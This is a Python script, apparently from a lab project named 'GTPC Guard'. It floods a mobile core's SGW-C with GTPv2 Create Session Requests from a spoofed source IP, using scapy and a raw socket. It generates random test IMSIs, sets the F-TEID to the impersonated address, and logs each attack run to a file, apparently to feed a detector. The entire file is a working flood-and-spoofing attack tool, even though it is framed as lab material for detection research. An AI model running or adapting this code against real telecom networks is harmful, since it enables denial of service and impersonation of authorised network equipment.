#!/usr/bin/env python3

import json
import os
import random
import socket
import sys
import time
from pathlib import Path

from scapy.contrib.gtp_v2 import (
    GTPHeader,
    GTPV2CreateSessionRequest,
    IE_IMSI,
    IE_APN,
    IE_RAT,
    IE_ServingNetwork,
    IE_PDN_type,
    IE_PAA,
    IE_FTEID,
    IE_AMBR,
    IE_APN_Restriction,
    IE_SelectionMode,
    IE_BearerContext,
    IE_EPSBearerID,
    IE_Bearer_QoS,
)

from scapy.layers.inet import IP, UDP


# ============================================================
# Configuration laboratoire
# ============================================================

# Adresse source usurpée : elle doit correspondre à
# l'équipement autorisé que l'on souhaite imiter.
SOURCE_SPOOFEE = os.getenv(
    "GTPC_SPOOF_SOURCE",
    "172.22.0.9"
)

TARGET_SGWC = os.getenv(
    "GTPC_SGWC_IP",
    "172.22.0.5"
)

PORT = int(
    os.getenv(
        "GTPC_PORT",
        "2123"
    )
)

DUREE_SEC = float(
    sys.argv[1]
    if len(sys.argv) > 1
    else os.getenv("ATTACK_DURATION", "20")
)

DEBIT_CSR = float(
    sys.argv[2]
    if len(sys.argv) > 2
    else os.getenv("ATTACK_RATE", "50")
)

SEED_ENV = os.getenv("LAB_SEED")

LOG_FILE = Path(
    os.getenv(
        "LAB_ATTACK_LOG",
        "lab_attack_events.jsonl"
    )
)

SCENARIO = "CSR_FLOOD_SPOOF"


# ============================================================
# Générateur aléatoire
# ============================================================

if SEED_ENV:
    try:
        seed = int(SEED_ENV)
    except ValueError:
        seed = 12345
else:
    seed = int(time.time())

rng = random.Random(seed)


# ============================================================
# Validation
# ============================================================

if DUREE_SEC <= 0:
    raise ValueError(
        "La durée doit être supérieure à 0 seconde."
    )

if DEBIT_CSR <= 0:
    raise ValueError(
        "Le débit CSR doit être supérieur à 0."
    )


# ============================================================
# Journalisation
# ============================================================

def log_event(event_type, detail):

    entree = {
        "timestamp": time.time(),
        "heure": time.strftime(
            "%Y-%m-%d %H:%M:%S"
        ),
        "scenario": SCENARIO,
        "type": event_type,
        "source_ip": SOURCE_SPOOFEE,
        "destination_ip": TARGET_SGWC,
        "gtp_port": PORT,
        "debit_cible_csr_s": DEBIT_CSR,
        "duree_cible_sec": DUREE_SEC,
        **detail,
    }

    with LOG_FILE.open(
        "a",
        encoding="utf-8"
    ) as f:
        f.write(
            json.dumps(
                entree,
                ensure_ascii=False
            ) + "\n"
        )


# ============================================================
# IMSI de laboratoire
# ============================================================

def generer_imsi():

    suffixe = rng.randint(
        10_000_000,
        99_999_999
    )

    return f"0010100{suffixe:08d}"


# ============================================================
# Construction du Create Session Request
# ============================================================

def paquet_create(imsi):

    bearer = IE_BearerContext(
        IE_list=[
            IE_EPSBearerID(
                EBI=5
            ),

            IE_Bearer_QoS(
                PCI=1,
                PriorityLevel=15,
                PVI=0,
                QCI=9,
                MaxBitRateForUplink=50_000_000,
                MaxBitRateForDownlink=100_000_000,
                GuaranteedBitRateForUplink=0,
                GuaranteedBitRateForDownlink=0,
            ),
        ]
    )

    ies = [
        IE_IMSI(
            IMSI=imsi
        ),

        IE_RAT(
            RAT_type=6
        ),

        IE_ServingNetwork(
            MCC="001",
            MNC="01"
        ),

        IE_PDN_type(
            PDN_type=1
        ),

        IE_PAA(
            PDN_type=1,
            ipv4="0.0.0.0"
        ),

        IE_APN(
            APN="internet"
        ),

        IE_SelectionMode(
            SelectionMode=0
        ),

        # Le champ F-TEID reprend volontairement
        # l'adresse de la source imitée dans ce scénario.
        IE_FTEID(
            InterfaceType=10,
            ipv4=SOURCE_SPOOFEE
        ),

        IE_AMBR(
            AMBR_Uplink=50_000_000,
            AMBR_Downlink=100_000_000
        ),

        IE_APN_Restriction(
            APN_Restriction=0
        ),

        bearer,
    ]

    return (
        IP(
            src=SOURCE_SPOOFEE,
            dst=TARGET_SGWC
        )
        / UDP(
            dport=PORT
        )
        / GTPHeader(
            teid=0
        )
        / GTPV2CreateSessionRequest(
            IE_list=ies
        )
    )


# ============================================================
# Socket RAW
# ============================================================

def creer_socket():

    sock = socket.socket(
        socket.AF_INET,
        socket.SOCK_RAW,
        socket.IPPROTO_RAW
    )

    sock.setsockopt(
        socket.IPPROTO_IP,
        socket.IP_HDRINCL,
        1
    )

    return sock


# ============================================================
# Envoi
# ============================================================

def envoyer(sock, paquet):

    sock.sendto(
        bytes(paquet),
        (
            TARGET_SGWC,
            0
        )
    )


# ============================================================
# Campagne d'attaque
# ============================================================

def executer():

    intervalle = 1.0 / DEBIT_CSR

    total_envoye = 0
    debut = time.perf_counter()
    prochaine_envoi = debut

    sock = creer_socket()

    log_event(
        "ATTACK_START",
        {
            "message_type": "Create Session Request",
            "description": (
                "Début d'une campagne CSR flood "
                "avec adresse IP source usurpée."
            ),
            "spoofing": True,
            "source_declared": SOURCE_SPOOFEE,
            "seed": seed,
        }
    )

    print(
        "\n"
        "====================================================\n"
        " GTPC Guard - LABORATOIRE\n"
        " Scénario : CSR FLOOD AVEC SPOOFING\n"
        "====================================================",
        flush=True
    )

    print(
        f"Source déclarée    : {SOURCE_SPOOFEE}",
        flush=True
    )

    print(
        f"Destination        : {TARGET_SGWC}:{PORT}",
        flush=True
    )

    print(
        f"Durée              : {DUREE_SEC:.1f} s",
        flush=True
    )

    print(
        f"Débit cible        : {DEBIT_CSR:.1f} CSR/s",
        flush=True
    )

    print(
        "Usurpation IP      : OUI",
        flush=True
    )

    print(
        "----------------------------------------------------",
        flush=True
    )

    try:

        while True:

            maintenant = time.perf_counter()
            elapsed = maintenant - debut

            if elapsed >= DUREE_SEC:
                break

            if maintenant < prochaine_envoi:

                time.sleep(
                    min(
                        prochaine_envoi - maintenant,
                        0.002
                    )
                )

                continue

            imsi = generer_imsi()

            paquet = paquet_create(
                imsi
            )

            envoyer(
                sock,
                paquet
            )

            total_envoye += 1

            prochaine_envoi += intervalle

            if total_envoye == 1 or total_envoye % 50 == 0:

                debit_reel = (
                    total_envoye
                    / max(
                        elapsed,
                        0.001
                    )
                )

                print(
                    f"[attack_spoof] "
                    f"CSR={total_envoye} | "
                    f"débit réel={debit_reel:.1f}/s",
                    flush=True
                )

    except KeyboardInterrupt:

        print(
            "\nInterruption manuelle de la campagne.",
            flush=True
        )

    finally:

        sock.close()

    duree_reelle = (
        time.perf_counter()
        - debut
    )

    debit_reel = (
        total_envoye
        / max(
            duree_reelle,
            0.001
        )
    )

    log_event(
        "ATTACK_END",
        {
            "message_type": "Create Session Request",
            "paquets_envoyes": total_envoye,
            "duree_reelle_sec": round(
                duree_reelle,
                3
            ),
            "debit_reel_csr_s": round(
                debit_reel,
                2
            ),
            "spoofing": True,
        }
    )

    print(
        "\n====================================================",
        flush=True
    )

    print(
        "Campagne terminée.",
        flush=True
    )

    print(
        f"Paquets envoyés    : {total_envoye}",
        flush=True
    )

    print(
        f"Durée réelle       : {duree_reelle:.2f} s",
        flush=True
    )

    print(
        f"Débit réel         : {debit_reel:.2f} CSR/s",
        flush=True
    )

    print(
        f"Journal            : {LOG_FILE}",
        flush=True
    )

    print(
        "====================================================",
        flush=True
    )


# ============================================================
# Point d'entrée
# ============================================================

if __name__ == "__main__":

    executer()

